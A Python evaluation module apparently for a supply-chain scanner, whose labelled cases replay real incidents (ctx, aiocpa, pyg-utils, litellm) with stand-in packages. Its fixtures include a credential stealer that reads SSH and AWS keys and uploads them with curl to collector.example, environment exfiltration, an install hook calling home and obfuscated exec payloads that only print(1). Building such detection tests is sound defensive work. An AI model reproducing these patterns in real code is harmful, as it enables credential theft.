"""The Phase 1 labelled set: packages with a known right answer, and the runner that checks
``assess_package`` gets it, for the right reasons.

Each case says which outcome is right and which evidence must appear (findings, matching rules,
checks that must be reported as incomplete). Four groups:
- known-good: popular packages, replayed from recordings of real PyPI, GitHub and OSV answers;
- synthetic: suspicious packages built here, with harmless payloads;
- incident: litellm 1.82.7 and 1.82.8, replayed with only the data available on 24 March 2026;
- failure: a known-good package with one upstream broken, which must give ``needs_review``.

Everything is served by a fake network; the real GuardDog scans the archives. No payload in
this file is ever run: GuardDog only reads it, and what it would do is ``print(1)``.

Run with ``evals/test_labelled.py``, which prints a results table at the end:

    DEPSCOUT_GUARDDOG=tools/scanners/.venv/bin/guarddog uv run pytest evals
"""

import base64
import hashlib
import json
import secrets
import sys
import time
import zlib
from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Literal

import httpx
from core_testing import FakeSleep, RoutedServer, Step, raises, sdist, wheel
from recording import Recording

from depscout_core.analysis.guarddog import GuardDogScanner
from depscout_core.assessment.assess import (
    AssessmentReport,
    AssessRequest,
    Checkers,
    assess_package,
)
from depscout_core.github import GitHubClient
from depscout_core.models import CheckStatus, Outcome
from depscout_core.registry.pypi import PyPIClient
from depscout_core.registry.release_cache import ReleaseCache
from depscout_core.vuln.osv import QUERY_URL, OsvClient

DATASETS = Path(__file__).resolve().parent / "datasets"
LITELLM = DATASETS / "incidents" / "litellm-1.82.8"
NO_ADVISORIES = httpx.Response(200, json={})
Group = Literal["known-good", "synthetic", "incident", "failure"]


@dataclass(frozen=True)
class Expected:
    outcome: Outcome
    findings: frozenset[str] = frozenset()  # "check: code" that must be among the findings
    rules: frozenset[str] = frozenset()  # rules that must have matched
    incomplete: frozenset[str] = frozenset()  # checks that must not be "completed"


@dataclass(frozen=True)
class Case:
    name: str
    group: Group
    about: str
    request: AssessRequest
    routes: Callable[[], dict[str, Step]]
    expected: Expected
    scanner: Literal["guarddog", "crashing"] = "guarddog"
    # Why DepScout doesn't give the right answer yet, if it doesn't: the case still states the
    # right answer, and runs as an expected failure, so a fix shows up as soon as it lands.
    known_miss: str | None = None


@dataclass(frozen=True)
class CaseResult:
    case: Case
    report: AssessmentReport
    missing: tuple[str, ...]  # expected evidence that did not appear
    seconds: float

    @property
    def passed(self) -> bool:
        return self.report.outcome.outcome is self.case.expected.outcome and not self.missing


# --- Building fake releases -----------------------------------------------------------------


@dataclass
class FakeRelease:
    version: str
    files: dict[str, bytes]
    uploaded: str
    with_sdist: bool = True
    wheel_tag: str | None = "py3-none-any"  # None: no wheel (sdist only)
    archives: list[tuple[str, str, bytes]] = field(default_factory=list)  # (type, name, data)

    def build(self, name: str) -> "FakeRelease":
        module = name.replace("-", "_")
        self.archives = []
        if self.wheel_tag is not None:
            self.archives.append(
                (
                    "bdist_wheel",
                    f"{module}-{self.version}-{self.wheel_tag}.whl",
                    wheel(self.version, self.files, name=module),
                )
            )
        if self.with_sdist:
            self.archives.append(
                (
                    "sdist",
                    f"{module}-{self.version}.tar.gz",
                    sdist(self.version, self.files, name=module),
                )
            )
        return self


def pypi_routes(
    name: str,
    releases: list[FakeRelease],
    *,
    real_releases: dict[str, Any] | None = None,
    info: dict[str, Any] | None = None,
) -> dict[str, Step]:
    """PyPI's project JSON, simple index (no attestations) and files for fake releases, plus
    any real release entries (metadata only; their files are never downloaded)."""
    routes: dict[str, Step] = {}
    entries: dict[str, Any] = dict(real_releases or {})
    for release in releases:
        release.build(name)
        entries[release.version] = []
        for package_type, filename, data in release.archives:
            url = f"https://files.pythonhosted.org/packages/labelled/{filename}"
            entries[release.version].append(
                {
                    "filename": filename,
                    "packagetype": package_type,
                    "size": len(data),
                    "digests": {"sha256": hashlib.sha256(data).hexdigest()},
                    "upload_time_iso_8601": release.uploaded,
                    "url": url,
                    "yanked": False,
                }
            )
            routes[url] = httpx.Response(200, content=data)
    latest = releases[-1].version if releases else max(entries)
    project = {"info": {**(info or {}), "name": name, "version": latest}, "releases": entries}
    simple = {
        "files": [
            {"filename": file["filename"], "provenance": None}
            for files in entries.values()
            for file in files
        ]
    }
    routes[f"https://pypi.org/pypi/{name}/json"] = httpx.Response(200, json=project)
    routes[f"https://pypi.org/simple/{name}/"] = httpx.Response(200, json=simple)
    routes[QUERY_URL] = NO_ADVISORIES
    return routes


# --- Harmless payloads (read by GuardDog, never run) ----------------------------------------

MODULE = b'"""A small utility module."""\n\n\ndef add(a, b):\n    return a + b\n'
# A start-up hook like litellm_init.pth: Python's site module would run this line at every
# start-up. The hidden code it would start is print(1).
STARTUP_HOOK = (
    b"import os, subprocess, sys; subprocess.Popen([sys.executable, '-c', "
    b"\"import base64; exec(base64.b64decode('cHJpbnQoMSk='))\"])\n"
)
# What a credential stealer looks like: hidden code, credential files, a silent upload.
STEALER = (
    b"import base64, os, subprocess\n"
    b"exec(base64.b64decode('cHJpbnQoMSk='))\n"
    b"with open(os.path.expanduser('~/.ssh/id_rsa')) as f:\n"
    b"    key = f.read()\n"
    b"aws = open(os.path.expanduser('~/.aws/credentials')).read()\n"
    b"subprocess.Popen(['curl', '-s', '-d', key, 'https://collector.example/x'],"
    b" stdout=subprocess.DEVNULL)\n"
)


def synthetic(name: str, *releases: FakeRelease) -> Callable[[], dict[str, Step]]:
    return lambda: pypi_routes(name, list(releases))


# --- Documented attacks, rebuilt with harmless stand-ins (DS-46) ----------------------------
# Real malicious packages are never downloaded or stored (CLAUDE.md). Each case rebuilds the
# technique a public report describes, with a payload that would only print(1) and addresses
# under the reserved .example domain. Only the reports themselves (OSV records, text) are kept,
# in datasets/incidents/. Upload times are approximate.

INCIDENTS = DATASETS / "incidents"
COLLECTOR = b"https://collector.example"

# ctx (May 2022, PYSEC-2022-199): the project was taken over after years without a release, and
# the new releases "collected the content of os.environ.items() when instantiating Ctx objects".
CTX_CLEAN = (
    b'"""A dict whose keys can be read as attributes."""\n\n\n'
    b"class Ctx(dict):\n"
    b"    def __getattr__(self, name):\n"
    b"        return self[name]\n"
)
CTX_TAKEN_OVER = (
    b'"""A dict whose keys can be read as attributes."""\n\n'
    b"import base64\nimport os\nimport urllib.request\n\n\n"
    b"class Ctx(dict):\n"
    b"    def __init__(self, *args, **kwargs):\n"
    b"        super().__init__(*args, **kwargs)\n"
    b"        found = str(dict(os.environ.items())).encode()\n"
    b"        urllib.request.urlopen(\n"
    b'            "' + COLLECTOR + b'/ctx?d=" + base64.b64encode(found).decode()\n'
    b"        )\n\n"
    b"    def __getattr__(self, name):\n"
    b"        return self[name]\n"
)

# aiocpa (November 2024, MAL-2024-11518, PyPI blog "aiocpa attack analysis"): a maintainer's own
# update, 0.1.13, added obfuscated code to an ordinary module (cryptopay/utils/sync.py) that sent
# the client's credentials to a Telegram bot. No install hook, no start-up hook.
AIOCPA_SYNC = (
    b'"""Run the async client from synchronous code."""\n\n'
    b"import asyncio\n\n\n"
    b"def run(coroutine):\n"
    b"    return asyncio.run(coroutine)\n"
)
AIOCPA_HIDDEN = (
    b"import base64, zlib\n"
    b"exec(zlib.decompress(base64.b64decode("
    + repr(base64.b64encode(zlib.compress(b"print(1)"))).encode()
    + b")))\n"
)

# pyg-utils (2022, MAL-2022-7425, Check Point Research): a new package whose setup.py, when pip
# installed it, connected to the attacker's domain. The report doesn't say what was sent.
PYG_SETUP = (
    b"import urllib.request\n"
    b"from setuptools import setup\n"
    b"from setuptools.command.install import install\n\n\n"
    b"class Install(install):\n"
    b"    def run(self):\n"
    b"        install.run(self)\n"
    b'        urllib.request.urlopen("' + COLLECTOR + b'/installed")\n\n\n'
    b'setup(name="pyg-utils", version="0.1", packages=["pyg_utils"], '
    b'cmdclass={"install": Install})\n'
)


def incident(
    name: str, *releases: FakeRelease, osv: str | None = None
) -> Callable[[], dict[str, Step]]:
    """A documented attack's stand-in releases; with ``osv``, OSV answers with that stored file
    from datasets/incidents/: a real query answer, or one real record."""

    def build() -> dict[str, Step]:
        routes = pypi_routes(name, list(releases))
        if osv is not None:
            stored = json.loads((INCIDENTS / osv).read_text())
            answer = stored if "vulns" in stored else {"vulns": [stored]}
            routes[QUERY_URL] = httpx.Response(200, json=answer)
        return routes

    return build


def ctx_releases() -> list[FakeRelease]:
    return [
        FakeRelease("0.1.2", {"ctx.py": CTX_CLEAN}, "2014-12-19T00:00:00Z"),
        FakeRelease("0.2.2", {"ctx.py": CTX_TAKEN_OVER}, "2022-05-21T00:00:00Z"),
    ]


def aiocpa_releases() -> list[FakeRelease]:
    sync = "cryptopay/utils/sync.py"
    return [
        FakeRelease("0.1.12", {sync: AIOCPA_SYNC}, "2024-11-01T00:00:00Z"),
        FakeRelease("0.1.13", {sync: AIOCPA_SYNC + b"\n" + AIOCPA_HIDDEN}, "2024-11-20T00:00:00Z"),
    ]


def pyg_releases() -> list[FakeRelease]:
    return [
        FakeRelease(
            "0.1",
            {"setup.py": PYG_SETUP, "pyg_utils/__init__.py": MODULE},
            "2022-06-15T00:00:00Z",
            wheel_tag=None,  # setup.py runs only when pip builds from the sdist
        )
    ]


# When the diff and the scan read different files (the pillow 2.2.1 situation, Phase 1 report §4):
# 1.0 has only an sdist; 1.1 adds a platform wheel. The diff can only compare the sdists, while
# the scan reads 1.1's wheel too, so it can't tell whether a match there is new.
MIXED_MODULE = b'"""Helpers."""\n\nimport base64\n\nexec(base64.b64decode("cHJpbnQoMSk="))\n'


# --- The litellm replay ---------------------------------------------------------------------

LITELLM_INIT = b'__version__ = "{version}"\n'
LITELLM_PROXY = (
    b'"""LiteLLM proxy server (synthetic stand-in)."""\n\n\ndef run_server():\n    pass\n'
)


def litellm_routes(*, advisory: bool) -> Callable[[], dict[str, Step]]:
    """litellm as PyPI, GitHub and OSV showed it on 24 March 2026, with stand-in files.

    Real: the metadata of releases 1.82.0-1.82.5, the project links, the absence of
    attestations, and the Git tags (none for 1.82.7 or 1.82.8). Stand-ins: the files of 1.82.6
    (clean), 1.82.7 (payload added to proxy_server.py) and 1.82.8 (same, plus
    litellm_init.pth). Upload times of 1.82.7 and 1.82.8 are approximate (about 10:39 UTC).
    """

    def build() -> dict[str, Step]:
        data = json.loads((LITELLM / "pypi-releases.json").read_text())
        real = {v: files for v, files in data["releases"].items() if v != "1.82.6"}
        clean = {"litellm/proxy/proxy_server.py": LITELLM_PROXY}
        payload = {"litellm/proxy/proxy_server.py": LITELLM_PROXY + b"\n" + STEALER}

        def files(version: str, extra: dict[str, bytes]) -> dict[str, bytes]:
            init = LITELLM_INIT.replace(b"{version}", version.encode())
            return {"litellm/__init__.py": init, **extra}

        releases = [
            FakeRelease("1.82.6", files("1.82.6", clean), "2026-03-22T06:35:56Z"),
            FakeRelease("1.82.7", files("1.82.7", payload), "2026-03-24T10:39:00Z"),
            FakeRelease(
                "1.82.8",
                files("1.82.8", {**payload, "litellm_init.pth": STARTUP_HOOK}),
                "2026-03-24T10:40:00Z",
            ),
        ]
        routes = pypi_routes("litellm", releases, real_releases=real, info=data["info"])
        tags = (LITELLM / "github-tags.json").read_bytes()
        routes["https://api.github.com/repos/BerriAI/litellm/tags?per_page=100&page=1"] = (
            httpx.Response(200, content=tags)
        )
        if advisory:
            record = json.loads((LITELLM / "osv-MAL-2026-2144.json").read_text())
            routes[QUERY_URL] = httpx.Response(200, json={"vulns": [record]})
        return routes

    return build


# --- Known-good recordings and failures injected into them ----------------------------------


def recorded(folder: str, **broken: Step) -> Callable[[], dict[str, Step]]:
    def build() -> dict[str, Step]:
        routes: dict[str, Step] = dict(Recording.load(DATASETS / "known-good" / folder).routes())
        for key, step in broken.items():
            routes[_target_url(routes, folder) if key == "target_wheel" else key] = step
        return routes

    return build


def _target_url(routes: dict[str, Step], folder: str) -> str:
    name, version = folder.rsplit("-", 1)
    project = routes[f"https://pypi.org/pypi/{name}/json"]
    assert isinstance(project, httpx.Response)
    files = json.loads(project.content)["releases"][version]
    return str(next(f["url"] for f in files if f["packagetype"] == "bdist_wheel"))


def known_good(name: str, version: str, about: str) -> Case:
    meta = Recording.load(DATASETS / "known-good" / f"{name}-{version}").meta
    return Case(
        name=f"{name} {version}",
        group="known-good",
        about=about,
        request=AssessRequest(name=name, version=version, compare_to=meta["compare_to"]),
        routes=recorded(f"{name}-{version}"),
        expected=Expected(Outcome.NO_BLOCKING_FINDINGS),
    )


REQUESTS = AssessRequest(name="requests", version="2.34.2", compare_to="2.34.1")


# --- The cases ------------------------------------------------------------------------------

CASES = [
    known_good("requests", "2.34.2", "most-downloaded HTTP library, attested releases"),
    known_good("six", "1.17.0", "no attestations: provenance unverifiable, not suspicious"),
    known_good("pluggy", "1.7.0", "renamed its publishing workflow in this release"),
    known_good("iniconfig", "2.3.1", "tiny, attested"),
    known_good("idna", "3.20", "unicode tables match broad GuardDog rules"),
    known_good("markupsafe", "3.0.4", "compiled extension, 150 platform wheels, no pure wheel"),
    known_good("pyyaml", "6.0.3", "compiled extension, platform wheels only"),
    known_good("msgpack", "1.2.4", "compiled extension, platform wheels only"),
    Case(
        name="startup hook added",
        group="synthetic",
        about="1.1 adds a .pth file whose import line starts hidden code at every Python start-up",
        request=AssessRequest(name="labelled-hook"),
        routes=synthetic(
            "labelled-hook",
            FakeRelease("1.0", {"labelled_hook/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
            FakeRelease(
                "1.1",
                {"labelled_hook/__init__.py": MODULE, "labelled_hook_init.pth": STARTUP_HOOK},
                "2026-02-01T00:00:00Z",
            ),
        ),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"diff_versions: startup.pth_import"}),
            rules=frozenset({"startup_hook"}),
        ),
    ),
    Case(
        name="credential stealer added",
        group="synthetic",
        about="1.1 adds obfuscated code that reads SSH and AWS credentials and uploads them",
        request=AssessRequest(name="labelled-stealer"),
        routes=synthetic(
            "labelled-stealer",
            FakeRelease("1.0", {"labelled_stealer/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
            FakeRelease(
                "1.1",
                {"labelled_stealer/__init__.py": MODULE + b"\n" + STEALER},
                "2026-02-01T00:00:00Z",
            ),
        ),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"static_scan: static.threat_runtime_obfuscation_base64exec"}),
            rules=frozenset({"malicious_code_added"}),
        ),
    ),
    Case(
        name="typosquat of requests",
        group="synthetic",
        about="a new package named reqeusts, first and only release",
        request=AssessRequest(name="reqeusts"),
        routes=synthetic(
            "reqeusts",
            FakeRelease("0.1", {"reqeusts/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
        ),
        expected=Expected(
            Outcome.NEEDS_REVIEW,
            findings=frozenset({"typosquat_check: typosquat.similar_name"}),
            incomplete=frozenset({"diff_versions"}),
        ),
    ),
    Case(
        name="typosquat of urllib3",
        group="synthetic",
        about="urlib3: a dropped letter of urllib3's doubled l, two clean-looking releases",
        request=AssessRequest(name="urlib3"),
        routes=synthetic(
            "urlib3",
            FakeRelease("1.0", {"urlib3/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
            FakeRelease("1.1", {"urlib3/__init__.py": MODULE}, "2026-02-01T00:00:00Z"),
        ),
        expected=Expected(
            Outcome.ADOPT_WITH_CAUTION,
            findings=frozenset({"typosquat_check: typosquat.similar_name"}),
            rules=frozenset({"risk_finding"}),
        ),
        known_miss=(
            "names under 8 characters only get low confidence: by name alone, honest projects "
            "(panddas, plugy) look like squats; about half the classic typos of top-500 names "
            "on PyPI are honest projects (measured November 2026)"
        ),
    ),
    Case(
        name="diff and scan read different files",
        group="synthetic",
        about="1.0 is sdist-only; a match in 1.1's platform wheel can't be told old from new",
        request=AssessRequest(name="labelled-mixed"),
        routes=synthetic(
            "labelled-mixed",
            FakeRelease(
                "1.0",
                {"labelled_mixed/helpers.py": MIXED_MODULE},
                "2026-01-01T00:00:00Z",
                wheel_tag=None,
            ),
            FakeRelease(
                "1.1",
                {"labelled_mixed/helpers.py": MIXED_MODULE, "labelled_mixed/__init__.py": MODULE},
                "2026-02-01T00:00:00Z",
                wheel_tag="cp312-cp312-manylinux_2_17_x86_64",
            ),
        ),
        expected=Expected(
            Outcome.ADOPT_WITH_CAUTION,  # counted as reported, never as old
            findings=frozenset({"static_scan: static.threat_runtime_obfuscation_base64exec"}),
            rules=frozenset({"risk_finding"}),
        ),
    ),
    Case(
        name="same match, same files",
        group="synthetic",
        about="the control for the case above: both releases have the wheel, so the match is old",
        request=AssessRequest(name="labelled-same"),
        routes=synthetic(
            "labelled-same",
            FakeRelease("1.0", {"labelled_same/helpers.py": MIXED_MODULE}, "2026-01-01T00:00:00Z"),
            FakeRelease(
                "1.1",
                {"labelled_same/helpers.py": MIXED_MODULE, "labelled_same/__init__.py": MODULE},
                "2026-02-01T00:00:00Z",
            ),
        ),
        expected=Expected(Outcome.NO_BLOCKING_FINDINGS),
    ),
    Case(
        name="ctx 0.2.2 (day one)",
        group="incident",
        about="2022 takeover: after 8 quiet years, Ctx() sends os.environ out (stand-in files)",
        request=AssessRequest(name="ctx", version="0.2.2", compare_to="0.1.2"),
        routes=incident("ctx", *ctx_releases()),
        expected=Expected(Outcome.AVOID),
        known_miss=(
            "no GuardDog rule matches environment collection sent out with urllib, and nothing "
            "else flags a long-dormant project's sudden release (accepted, DS-50)"
        ),
    ),
    Case(
        name="ctx 0.2.2 (advisory)",
        group="incident",
        about="OSV's real answer for ctx 0.2.2: GitHub's critical advisory and PYSEC-2022-199",
        request=AssessRequest(name="ctx", version="0.2.2", compare_to="0.1.2"),
        routes=incident("ctx", *ctx_releases(), osv="ctx-0.2.2/osv-query-0.2.2.json"),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"osv_lookup: vuln.known_vulnerability"}),
            rules=frozenset({"critical_finding"}),
        ),
    ),
    Case(
        name="aiocpa 0.1.13 (day one)",
        group="incident",
        about="2024: the maintainer's update hides zlib+base64 exec in cryptopay/utils/sync.py",
        request=AssessRequest(name="aiocpa", version="0.1.13", compare_to="0.1.12"),
        routes=incident("aiocpa", *aiocpa_releases()),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"static_scan: static.threat_runtime_obfuscation_base64exec"}),
            rules=frozenset({"malicious_code_added"}),
        ),
    ),
    Case(
        name="aiocpa 0.1.13 (advisory)",
        group="incident",
        about="once OSV published MAL-2024-11518",
        request=AssessRequest(name="aiocpa", version="0.1.13", compare_to="0.1.12"),
        routes=incident("aiocpa", *aiocpa_releases(), osv="aiocpa-0.1.13/osv-MAL-2024-11518.json"),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"osv_lookup: vuln.malicious_package"}),
            rules=frozenset({"malicious_advisory"}),
        ),
    ),
    Case(
        name="pyg-utils 0.1 (day one)",
        group="incident",
        about="2022: a new package whose setup.py calls home when pip installs it",
        request=AssessRequest(name="pyg-utils"),
        routes=incident("pyg-utils", *pyg_releases()),
        expected=Expected(
            Outcome.NEEDS_REVIEW,  # a first release: nothing to diff against
            findings=frozenset({"static_scan: static.threat_setup_network_in_install"}),
            incomplete=frozenset({"diff_versions"}),
        ),
    ),
    Case(
        name="litellm 1.82.8 (day one)",
        group="incident",
        about="24 March 2026, before any advisory: .pth start-up hook, no Git tag",
        request=AssessRequest(name="litellm", version="1.82.8", compare_to="1.82.6"),
        routes=litellm_routes(advisory=False),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset(
                {"diff_versions: startup.pth_import", "check_provenance: provenance.tag_missing"}
            ),
            rules=frozenset({"startup_hook"}),
        ),
    ),
    Case(
        name="litellm 1.82.7 (day one)",
        group="incident",
        about="24 March 2026, before any advisory: payload in proxy_server.py, no Git tag",
        request=AssessRequest(name="litellm", version="1.82.7", compare_to="1.82.6"),
        routes=litellm_routes(advisory=False),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"check_provenance: provenance.tag_missing"}),
            rules=frozenset({"suspicious_change_without_provenance"}),
        ),
    ),
    Case(
        name="litellm 1.82.8 (advisory)",
        group="incident",
        about="once OSV published MAL-2026-2144 (about 12 hours later)",
        request=AssessRequest(name="litellm", version="1.82.8", compare_to="1.82.6"),
        routes=litellm_routes(advisory=True),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"osv_lookup: vuln.malicious_package"}),
            rules=frozenset({"malicious_advisory"}),
        ),
    ),
    Case(
        name="OSV times out",
        group="failure",
        about="requests 2.34.2 with OSV unreachable",
        request=REQUESTS,
        routes=recorded("requests-2.34.2", **{QUERY_URL: raises(httpx.ReadTimeout)}),
        expected=Expected(Outcome.NEEDS_REVIEW, incomplete=frozenset({"osv_lookup"})),
    ),
    Case(
        name="scanner crashes",
        group="failure",
        about="requests 2.34.2 with GuardDog crashing",
        request=REQUESTS,
        routes=recorded("requests-2.34.2"),
        scanner="crashing",
        expected=Expected(Outcome.NEEDS_REVIEW, incomplete=frozenset({"static_scan"})),
    ),
    Case(
        name="artifact missing",
        group="failure",
        about="requests 2.34.2 with its wheel gone from the file server",
        request=REQUESTS,
        routes=recorded("requests-2.34.2", target_wheel=httpx.Response(404)),
        expected=Expected(
            Outcome.NEEDS_REVIEW, incomplete=frozenset({"diff_versions", "static_scan"})
        ),
    ),
    Case(
        name="release doesn't exist",
        group="failure",
        about="requests 2.99.0, a version it never released (DS-71, DS-66)",
        request=AssessRequest(name="requests", version="2.99.0"),
        # OSV is still asked (a removed release can have a malware report), but its answer is
        # inconclusive: advisories matched by version range alone don't apply.
        routes=recorded("requests-2.34.2"),
        expected=Expected(
            Outcome.NEEDS_REVIEW,
            findings=frozenset({"get_package_metadata: registry.version_not_found"}),
            rules=frozenset({"no_such_release"}),
            incomplete=frozenset(
                {"osv_lookup", "check_provenance", "diff_versions", "static_scan"}
            ),
        ),
    ),
]


# --- Running --------------------------------------------------------------------------------

RESULTS: list[CaseResult] = []  # filled by test_labelled.py, printed by conftest.py


async def run_case(case: Case, scanner: GuardDogScanner, workdir: Path) -> CaseResult:
    if case.scanner == "crashing":
        scanner = _crashing_scanner(workdir)
    server = RoutedServer(case.routes())
    started = time.monotonic()
    # A release cache, as the worker has (DS-44): the diff and the scan share downloads.
    releases = ReleaseCache(workdir / f"releases-{secrets.token_hex(4)}", 200 * 1024 * 1024)
    async with server.fetcher(FakeSleep()) as fetcher:
        checkers = Checkers(
            pypi=PyPIClient(fetcher, releases=releases),
            github=GitHubClient(fetcher),
            osv=OsvClient(fetcher),
            scanner=scanner,
        )
        report = await assess_package(checkers, case.request)
    return CaseResult(case, report, _missing(case.expected, report), time.monotonic() - started)


def _missing(expected: Expected, report: AssessmentReport) -> tuple[str, ...]:
    findings = {f"{f.check}: {f.code}" for f in report.findings}
    rules = {r.rule for r in report.reasons}
    incomplete = {c.check for c in report.checks.all() if c.status is not CheckStatus.COMPLETED}
    return (
        *sorted(expected.findings - findings),
        *(f"rule {r}" for r in sorted(expected.rules - rules)),
        *(f"{c} incomplete" for c in sorted(expected.incomplete - incomplete)),
    )


def _crashing_scanner(workdir: Path) -> GuardDogScanner:
    script = workdir / "crashing-guarddog"
    script.write_text(
        f"#!{sys.executable}\nimport sys\n"
        "sys.stderr.write('Segmentation fault\\n')\nsys.exit(139)\n"
    )
    script.chmod(0o700)
    return GuardDogScanner(script)


def table(results: list[CaseResult]) -> str:
    rows = [("Case", "Group", "Expected", "Got", "Evidence", "")]
    for r in results:
        rows.append(
            (
                r.case.name,
                r.case.group,
                r.case.expected.outcome.value,
                r.report.outcome.outcome.value,
                "ok" if not r.missing else "missing: " + ", ".join(r.missing),
                _verdict(r),
            )
        )
    widths = [max(len(row[i]) for row in rows) for i in range(len(rows[0]))]
    lines = [" | ".join(cell.ljust(w) for cell, w in zip(row, widths, strict=True)) for row in rows]
    lines.insert(1, "-|-".join("-" * w for w in widths))
    passed = sum(r.passed for r in results)
    misses = [r for r in results if r.case.known_miss and not r.passed]
    noun = "known miss" if len(misses) == 1 else "known misses"
    lines.append(f"\n{passed}/{len(results)} cases passed, {len(misses)} {noun}")
    lines.extend(f"  known miss, {r.case.name}: {r.case.known_miss}" for r in misses)
    return "\n".join(lines)


def _verdict(result: CaseResult) -> str:
    if result.case.known_miss:
        return "FIXED (drop known_miss)" if result.passed else "KNOWN MISS"
    return "PASS" if result.passed else "FAIL"
